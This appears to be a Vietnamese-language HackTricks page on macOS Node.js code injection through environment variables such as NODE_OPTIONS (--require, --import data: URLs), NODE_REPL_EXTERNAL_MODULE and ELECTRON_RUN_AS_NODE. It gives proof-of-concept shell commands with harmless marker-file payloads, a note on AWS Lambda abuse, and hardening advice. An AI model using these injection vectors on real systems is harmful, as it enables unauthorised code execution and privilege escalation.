# <span class="translation-source-anchor" id="macos-nodejs-applications-injection"></span>Chèn mã vào ứng dụng Node.js trên macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Tổng quan

Nếu kẻ tấn công có thể kiểm soát môi trường của một tiến trình cuối cùng khởi chạy **Node.js** (trực tiếp là tệp nhị phân `node`, hoặc bất kỳ CLI nào dựa trên Node như `npm`, `npx`, `yarn`, `pnpm`, `eslint`, `tsc`, `next`, …), một số biến môi trường khiến runtime **tải và thực thi JavaScript do kẻ tấn công kiểm soát trước khi chương trình đích chạy**. Đây là một phương thức thực thi mã tương đương với các nhóm `PERL5OPT`/`RUBYOPT`/`_JAVA_OPTIONS` của các runtime khác.

Mã được tải trước chạy **trong cùng một tiến trình** , với cùng uid, môi trường, bộ mô tả tệp và quyền như nạn nhân, vì vậy đây là một vector chèn mã/nâng quyền rõ ràng mỗi khi một tiến trình có đặc quyền cao hơn khởi chạy Node với môi trường được kế thừa hoặc chịu ảnh hưởng của kẻ tấn công.

## <span class="translation-source-anchor" id="node_options----require-file-backed"></span>`NODE_OPTIONS` — `--require` (dựa trên tệp)

`NODE_OPTIONS` được phân tích như thể nội dung của nó là các cờ dòng lệnh bổ sung. `--require` (`-r`) tải trước một mô-đun CommonJS **trước** điểm vào, nên mã cấp cao nhất của nó chạy trước.<sup>[[1]](#references)</sup>

```bash
# Target script
echo "console.log('target script ran')" > /tmp/victim.js

# Attacker-controlled preload module
echo "require('fs').writeFileSync('/tmp/node-require-executed','x'); console.log('[require preload]')" > /tmp/preload.js

NODE_OPTIONS="--require /tmp/preload.js" node /tmp/victim.js
# [require preload]
# target script ran
```

## <span class="translation-source-anchor" id="node_options----import-with-a-data-url-fileless"></span>`NODE_OPTIONS` — `--import` với URL `data:` (không dùng tệp)

Kể từ **Node 20.6** , `--import` chấp nhận URL `data:text/javascript,<code>`, cho phép tải trước JavaScript dạng mô-đun ES **trực tiếp, không cần tệp trên đĩa hay thư mục mô-đun**. Mã phải được **mã hóa URL hoàn toàn** (dấu cách hoặc `#` thô sẽ cắt ngắn URL data và gây ra `SyntaxError`).<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# Build a fully URL-encoded data: URL payload
node -e 'const js="import(\"fs\").then(f=>f.writeFileSync(\"/tmp/node-import-executed\",\"x\"));console.log(\"[import preload]\")"; console.log("data:text/javascript,"+encodeURIComponent(js))' > /tmp/dataurl.txt

NODE_OPTIONS="--import $(cat /tmp/dataurl.txt)" node /tmp/victim.js
# [import preload]
# target script ran
```

Đây là kỹ thuật bị lạm dụng trên đám mây, chẳng hạn chèn `NODE_OPTIONS` vào cấu hình hàm AWS Lambda (`lambda:UpdateFunctionConfiguration`, không cần `iam:PassRole`) để chạy mã với vai trò thực thi.

> [!TIP]
> `NODE_OPTIONS` **không thể** chạy mã trực tiếp: các cờ như `--eval`/`-e`, `-p` hoặc đường dẫn tập lệnh đều bị từ chối rõ ràng (`node: --eval is not allowed in NODE_OPTIONS`). Thay vào đó, hãy dùng `--require`/`--import` để trỏ đến mã.

## <span class="translation-source-anchor" id="node_options--custom-loaders--other-startup-flags"></span>`NODE_OPTIONS` — trình tải tùy chỉnh / các cờ khởi động khác

`NODE_OPTIONS` cũng hỗ trợ các cờ khác ảnh hưởng đến quá trình khởi động mà tác dụng phụ của chúng là chạy mã do kẻ tấn công kiểm soát, chẳng hạn như hook trình tải ESM:

```bash
# Node >= 20.6 (loader hooks run in a separate thread)
NODE_OPTIONS="--import ./hooks.mjs" node app.mjs
# Older Node
NODE_OPTIONS="--experimental-loader ./hooks.mjs" node app.mjs
```

Bất kỳ trình khởi chạy nào dựa trên Node tạo tiến trình con `node` thường **truyền tiếp `NODE_OPTIONS`**, vì vậy chỉ cần chèn một lần là có thể ảnh hưởng đến cả chuỗi công cụ (`npm run …`, `npx`, công cụ dựng, trình chạy kiểm thử, máy chủ ngôn ngữ).

## `NODE_REPL_EXTERNAL_MODULE`

Khi Node khởi động một **REPL tương tác** , nó tải mô-đun được chỉ định bởi `NODE_REPL_EXTERNAL_MODULE` và thực thi mã cấp cao nhất của mô-đun đó. Điều này hữu ích khi nạn nhân khởi chạy shell `node`/`node -i` tương tác (công cụ phát triển, bảng điều khiển bảo trì).<sup>[[3]](#references)</sup>

```bash
echo "require('fs').writeFileSync('/tmp/node-repl-executed','x'); module.exports={};" > /tmp/replmod.js
printf '.exit\n' | NODE_REPL_EXTERNAL_MODULE=/tmp/replmod.js node -i
ls -la /tmp/node-repl-executed
```

> [!WARNING]
> `NODE_REPL_EXTERNAL_MODULE` được **bỏ qua** có chủ đích khi dùng biện pháp bảo vệ [`kDisableNodeOptionsEnv`](https://nodejs.org/api/cli.html) để tạo tiến trình con, nhưng REPL tương tác được khởi chạy trực tiếp vẫn hỗ trợ biến này.

## Electron (`ELECTRON_RUN_AS_NODE`)

Các ứng dụng Electron mở lại toàn bộ runtime Node khi được khởi chạy với **`ELECTRON_RUN_AS_NODE=1`**; khi đó, tất cả các vector `NODE_OPTIONS` nêu trên đều áp dụng cho tệp nhị phân Electron (thường đã được ký/cấp quyền). Xem:

{{#ref}}
macos-electron-applications-injection.md
{{#endref}}

## <span class="translation-source-anchor" id="other-js-runtimes"></span>Các runtime JavaScript khác

- **Bun** đọc `NODE_OPTIONS` để tương thích và hỗ trợ `--preload` riêng (có thể cấu hình qua `bunfig.toml`).
- **Deno** không hỗ trợ `NODE_OPTIONS`; thay vào đó, nó yêu cầu các cờ tường minh (`--import`, `--preload`), nên không dễ bị tấn công qua biến `NODE_OPTIONS` được kế thừa.

Luôn xác nhận chính xác môi trường chạy và phiên bản, vì các cờ được chấp nhận thay đổi giữa các bản phát hành.

## <span class="translation-source-anchor" id="hardening"></span>Tăng cường bảo mật

- Loại bỏ `NODE_OPTIONS`, `NODE_REPL_EXTERNAL_MODULE` và `ELECTRON_RUN_AS_NODE` khỏi môi trường trước khi khởi chạy Node từ ngữ cảnh có đặc quyền cao hơn; khởi chạy tiến trình con bằng môi trường đã được làm sạch.
- Coi khả năng thiết lập môi trường của mục tiêu (chèn cấu hình, `launchd`/`launchctl setenv`, plist/`EnvironmentVariables`, biến CI, cấu hình Lambda/container) tương đương với việc thực thi mã trong mọi tiến trình Node mà nó khởi chạy.
- Giám sát việc thực thi tiến trình đối với các biến này, tương tự như cách [Shield](https://github.com/theevilbit/Shield) cảnh báo về `ELECTRON_RUN_AS_NODE` và các biến chèn dyld.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Tài liệu CLI của Node.js — `NODE_OPTIONS`, `--require`, `--import`](https://nodejs.org/api/cli.html#node_optionsoptions)
- [2] [ESM của Node.js — `--import` và URL `data:`](https://nodejs.org/api/esm.html#data-imports)
- [3] [REPL của Node.js — `NODE_REPL_EXTERNAL_MODULE`](https://nodejs.org/api/repl.html#environment-variable-options)

{{#include ../../../banners/hacktricks-training.md}}
